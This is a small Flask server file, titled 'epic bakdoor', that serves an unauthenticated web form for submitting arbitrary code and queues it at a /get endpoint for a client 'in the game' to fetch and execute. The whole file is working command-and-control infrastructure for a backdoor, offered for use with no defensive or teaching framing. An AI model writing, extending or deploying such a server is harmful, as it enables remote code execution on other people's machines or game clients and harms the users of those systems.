from flask import Flask, request, jsonify, render_template_string
import os

app = Flask(__name__)

pending_scripts = []

html_template = """
<!doctype html>
<html>
<head><title>epic bakdoor</title></head>
<body>
<h1>what the ligma</h1>
<form method="post" action="/post">
<textarea name="code" rows="15" cols="90"></textarea><br><br>
<input type="submit" value="EXECUTE">
</form>
</body>
</html>
"""

@app.route('/', methods=['GET'])
def home():
    return render_template_string(html_template)

@app.route('/post', methods=['POST'])
def post_code():
    code = request.form.get('code')
    if code and code.strip():
        pending_scripts.append(code.strip())
        return 'code received and queued for execution in the game - team epic rules'
    return 'no code', 400

@app.route('/get', methods=['GET'])
def get_code():
    if pending_scripts:
        code = pending_scripts.pop(0)
        return jsonify({'code': code})
    return jsonify({'code': None})

# no run block needed render handles it
